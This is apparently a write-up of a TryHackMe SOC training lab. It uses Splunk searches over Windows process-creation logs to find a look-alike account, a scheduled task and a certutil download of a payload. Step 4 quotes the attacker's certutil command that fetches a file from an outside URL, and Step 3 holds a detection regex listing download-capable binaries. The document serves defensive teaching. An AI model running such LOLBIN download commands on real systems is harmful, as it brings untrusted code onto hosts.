# Benign: Compromised HR Host, LOLBIN Payload Download

**Incident investigation report** | TryHackMe Benign (SIEM Triage for SOC challenge) | Splunk

| **Client / domain** | cybertees.local                             |
|---------------------|---------------------------------------------|
| **Affected host**   | HR_01 (HR department)                       |
| **Incident window** | 2022-03-04 to 2022-03-05                    |
| **Data source**     | Splunk, index win_eventlogs (Event ID 4688) |
| **Severity**        | **High**                                    |
| **Status**          | Investigation complete                      |
| **Report date**     | December 20, 2026                           |
| **Engagement**      | TryHackMe Benign (training lab)             |

## Executive summary

HR user haroon used the built-in Windows tool certutil.exe on HR_01 to
download a payload (benign.exe) from the file-sharing site controlc.com.
A look-alike account, Amel1a, and a scheduled task created by HR user
Chris.fort point to further attacker activity on the network.

### Key findings

| **Finding**        | **Detail**                                    |
|--------------------|-----------------------------------------------|
| Malicious download | haroon, certutil.exe, 2022-03-04 10:38:28     |
| Payload            | benign.exe from https://controlc.com/e4d11035 |
| Imposter account   | Amel1a (imitates Amelia, Marketing)           |
| Scheduled task     | Chris.fort (HR), 2022-03-05 13:04:12          |

## Scenario

One of the client's IDS sensors flagged a suspicious process execution
suggesting that a host in the HR department was compromised. Tools
related to network information gathering and scheduled tasks had been
run, which confirmed the suspicion. Because of limited resources, only
process execution logs (Event ID 4688) were collected and ingested into
Splunk under the index win_eventlogs, about 14,000 events in total.

The network is split into three departments, which helps decide what
activity is normal for each user:

| Department | Users                |
|------------|----------------------|
| IT         | James, Moin, Katrina |
| HR         | Haroon, Chris, Diana |
| Marketing  | Bell, Amelia, Deepak |

## Step 1: Find the imposter account

The first search counts events per user across the whole index. Any
account name that is not on the department list, or that appears only a
handful of times, stands out.

```spl
index=win_eventlogs
| stats count by UserName
```

The search returned 13,959 events across 11 user names. One name,
"Amel1a" (with the digit 1 in place of the letter i), has a single
event, while the real Amelia has 1,071. This is an account created to
impersonate Amelia from the Marketing department.

![01-user-event-counts](images/01-user-event-counts.jpg)

*Figure 1. Event count by UserName, with the imposter account Amel1a*

## Step 2: Find the HR user who created a scheduled task

Scheduled task creation is logged as Windows event 4698. In this dataset
the value appears in the ProcessID field, so the search filters on it
and tables the time, host and user:

```spl
index=win_eventlogs
| where ProcessID="4698"
| table _time, host, ProcessID, UserName
```

Four events came back, from James and Moin (IT), deepak (Marketing) and
Chris.fort (HR). The only HR user in the results is Chris.fort, who
created the task on 2022-03-05 at 13:04:12 on the host cybertees.

![02-scheduled-task-events](images/02-scheduled-task-events.jpg)

*Figure 2. Scheduled task events, with the HR user Chris.fort*

## Step 3: Find the HR user who ran a LOLBIN to download a payload

Living off the land binaries (LOLBINs) are legitimate Windows programs
that attackers use for malicious work, such as downloading files, so
that they blend in with normal activity. The LOLBAS project lists them
along with the functions each can be abused for. Several have a Download
function, including Bitsadmin.exe, CertReq.exe and Certutil.exe.

![03-lolbas-certutil](images/03-lolbas-certutil.jpg)

*Figure 3. LOLBAS project list, with Certutil.exe and its Download
function*

A first pass that filtered on a long list of .exe names still returned
too many events to review. The search was narrowed in two ways: limit it
to the three HR hosts, and use match() with a case-insensitive regular
expression ((?i)) so that one condition catches every common download or
execution binary regardless of capitalisation.

```spl
index=win_eventlogs HostName IN ("HR_01", "HR_02", "HR_03")
| where match(ProcessName, "(?i)(certutil|bitsadmin|powershell|pwsh|cmd|mshta|rundll32|regsvr32|curl|wget|msiexec)")
| table _time, UserName, HostName, ProcessName, CommandLine
```

This returned 23 events. Most are PowerShell runs of scripts such as
getuserlist.ps1 and provision.ps1 by IT staff. One event is different:
the HR user haroon ran certutil.exe on HR_01 with a command line that
pulls a file from an external URL. The output file name, benign.exe,
matches the name of the room.

![04-filtered-lolbin-results](images/04-filtered-lolbin-results.jpg)

*Figure 4. Filtered results, with haroon's certutil.exe download on
HR_01*

## Step 4: Review the full event

Expanding the event gives the full context of the download:

- Time: 2022-03-04 10:38:28 (EventTime 2022-03-04T10:38:28Z)

- User: haroon, domain cybertees.local

- Host: HR_01

- Process: C:\Windows\System32\certutil.exe, ProcessID 9912,
  NewProcessId 0x82194b

- Event ID: 4688 (Process Creation), AUDIT_SUCCESS

- Command line: `certutil.exe -urlcache -f https://controlc.com/e4d11035 benign.exe`

The -urlcache -f flags tell certutil to fetch the URL and write it to
disk, overwriting any existing file. This is a known abuse of certutil
for ingress tool transfer (MITRE ATT&CK T1105).

![05-certutil-event-detail](images/05-certutil-event-detail.jpg)

*Figure 5. Full event detail for the certutil.exe download*

What this event tells us:

- LOLBIN used: certutil.exe

- Date of execution: 2022-03-04

- Third-party file-sharing site: controlc.com

- Payload file name: benign.exe

- Full download URL: https://controlc.com/e4d11035

## Takeaways

- Counting events by user is a fast way to spot look-alike accounts such
  as Amel1a.

- Mapping users to departments shows which activity is out of place, for
  example an HR user creating scheduled tasks.

- The LOLBAS project is a practical reference for which built-in
  binaries can download files.

- Narrowing by host and using match() with a case-insensitive regex cut
  thousands of events down to 23.

## Module completion

Benign is the final challenge room of the TryHackMe SIEM Triage for SOC
module.

![06-module-completion](images/06-module-completion.jpg)

*Figure 7. Benign completed in the SIEM Triage for SOC module*
